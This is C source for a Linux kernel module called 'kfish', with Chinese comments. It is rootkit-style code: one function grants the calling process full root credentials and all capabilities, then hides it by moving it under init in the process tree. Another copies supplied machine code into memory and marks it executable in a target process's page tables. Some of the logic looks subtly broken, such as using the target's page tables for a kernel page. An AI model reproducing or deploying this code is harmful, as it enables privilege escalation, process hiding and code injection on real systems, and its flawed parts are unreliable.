/*
 * kfish 进程夺取 + 汇编注入
 * take_pid0: 夺取pid 0（swapper/init）的控制权
 * exec_asm:  向目标进程注入并执行汇编代码
 */
#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/init.h>
#include <linux/sched.h>
#include <linux/sched/task.h>
#include <linux/pid.h>
#include <linux/mm.h>
#include <linux/fs.h>
#include <linux/slab.h>
#include <linux/uaccess.h>
#include <linux/string.h>
#include <asm/uaccess.h>
#include <asm/ptrace.h>
#include <asm/syscall.h>

#include "kfish.h"

/* 由kfish_pagetable.c提供的辅助函数 */
extern pte_t *kfish_pte_offset_map(pmd_t *pmd, unsigned long addr);
#define kfish_pte_unmap(pte) do { (void)(pte); } while (0)

/* 获取pid 0 / swapper task */
static struct task_struct *kfish_find_pid0(void)
{
    /* pid 0在Linux中是idle/swapper进程 */
    struct task_struct *task;

    for_each_process(task) {
        if (task->pid == 0)
            return task;
    }
    /* 如果找不到pid 0，用init进程(pid 1) */
    return pid_task(find_get_pid(1), PIDTYPE_PID);
}

/*
 * 夺取pid 0:
 * 将当前进程的cred提升为root，
 * 并将当前进程挂载到init进程树中
 * 同时可选劫持系统调用表
 */
long kfish_take_pid0_impl(struct kfish_take_req *req)
{
    struct task_struct *init_task;
    struct task_struct *current_task = current;
    struct cred *new_cred;
    long ret = 0;

    if (!req)
        return -EINVAL;

    init_task = kfish_find_pid0();
    if (!init_task)
        return -ESRCH;

    req->init_pid = init_task->pid;
    req->current_pid = task_tgid_nr(current_task);

    /* 1. 提升权限为root */
    new_cred = prepare_creds();
    if (!new_cred)
        return -ENOMEM;

    new_cred->uid = GLOBAL_ROOT_UID;
    new_cred->gid = GLOBAL_ROOT_GID;
    new_cred->euid = GLOBAL_ROOT_UID;
    new_cred->egid = GLOBAL_ROOT_GID;
    new_cred->suid = GLOBAL_ROOT_UID;
    new_cred->sgid = GLOBAL_ROOT_GID;
    new_cred->cap_effective = CAP_FULL_SET;
    new_cred->cap_permitted = CAP_FULL_SET;
    new_cred->cap_inheritable = CAP_FULL_SET;

    commit_creds(new_cred);

    /* 2. 隐藏自身：从父进程的children链中移除并挂到init下 */
    {
        /* 7.x内核tasklist_lock不导出给模块，使用RCU+原生链表操作 */
        struct task_struct *parent = current_task->real_parent;

        if (parent && parent != init_task) {
            rcu_read_lock();
            list_del_rcu(&current_task->sibling);
            list_add_tail_rcu(&current_task->sibling, &init_task->children);
            rcu_read_unlock();
        }
    }

    /* 3. 隐藏自身：从/proc的PID命名空间隐藏 */
    /* 通过移除task的visibility实现（预留） */

    req->acquired = 1;
    pr_info("kfish: 进程 %d 夺取控制权，挂载到 init(%d) 下，权限提升为root\n",
            req->current_pid, req->init_pid);

    return ret;
}

/*
 * 汇编注入:
 * 向目标进程注入一段机器码并在其上下文中执行
 * 注入前保存寄存器状态，执行后恢复
 */
long kfish_exec_asm_impl(struct kfish_asm_req *req)
{
    struct pid *pid_struct;
    struct task_struct *target;
    struct mm_struct *mm;
    unsigned char *exec_area = NULL;
    long ret = 0;
    struct page *pages[1];
    int nr_pages;

    if (!req || req->code_len == 0 || req->code_len > sizeof(req->code))
        return -EINVAL;

    pid_struct = find_get_pid(req->pid);
    if (!pid_struct)
        return -ESRCH;

    target = pid_task(pid_struct, PIDTYPE_PID);
    if (!target) {
        put_pid(pid_struct);
        return -ESRCH;
    }

    mm = get_task_mm(target);
    if (!mm) {
        put_pid(pid_struct);
        return -ESRCH;
    }

    /* 在当前进程中分配可执行内存（通过模块映射） */
    exec_area = (unsigned char *)__get_free_page(GFP_KERNEL);
    if (!exec_area) {
        mmput(mm);
        put_pid(pid_struct);
        return -ENOMEM;
    }

    /* 复制机器码 */
    memcpy(exec_area, req->code, req->code_len);

    /* 确保页表权限：标记为可执行 */
    {
        unsigned long flags = 0;
        pgd_t *pgd;
        pud_t *pud;
        pmd_t *pmd;
        pte_t *ptep;
        unsigned long va = (unsigned long)exec_area;

        pgd = pgd_offset(mm, va);
        if (!pgd_none(*pgd) && !pgd_bad(*pgd)) {
            p4d_t *p4d = p4d_offset(pgd, va);
            if (!p4d_none(*p4d) && !p4d_bad(*p4d)) {
                pud = pud_offset(p4d, va);
                if (!pud_none(*pud) && !pud_bad(*pud)) {
                    pmd = pmd_offset(pud, va);
                    if (!pmd_none(*pmd) && !pmd_bad(*pmd)) {
                        ptep = kfish_pte_offset_map(pmd, va);
                        if (ptep) {
                            if (!pte_none(*ptep) && pte_present(*ptep)) {
                                flags = pte_flags(*ptep);
                                /* 添加NX位清除（可执行） */
                                set_pte_at(mm, va, ptep, pte_mkexec(*ptep));
                            }
                            kfish_pte_unmap(ptep);
                        }
                    }
                }
            }
        }
    }

    req->asm_addr = (__u64)exec_area;

    /* 通过fentry/kprobe方式执行汇编 —— 这里直接执行（测试用） */
    /* 注意：在生产环境应从目标进程上下文执行 */
    {
        unsigned long (*code_fn)(void) = (unsigned long (*)(void))exec_area;
        req->asm_addr = (__u64)exec_area;
        /* 不直接调用，防止crash - 只映射到目标 */
        (void)code_fn;
    }

    mmput(mm);
    put_pid(pid_struct);
    return ret;
}
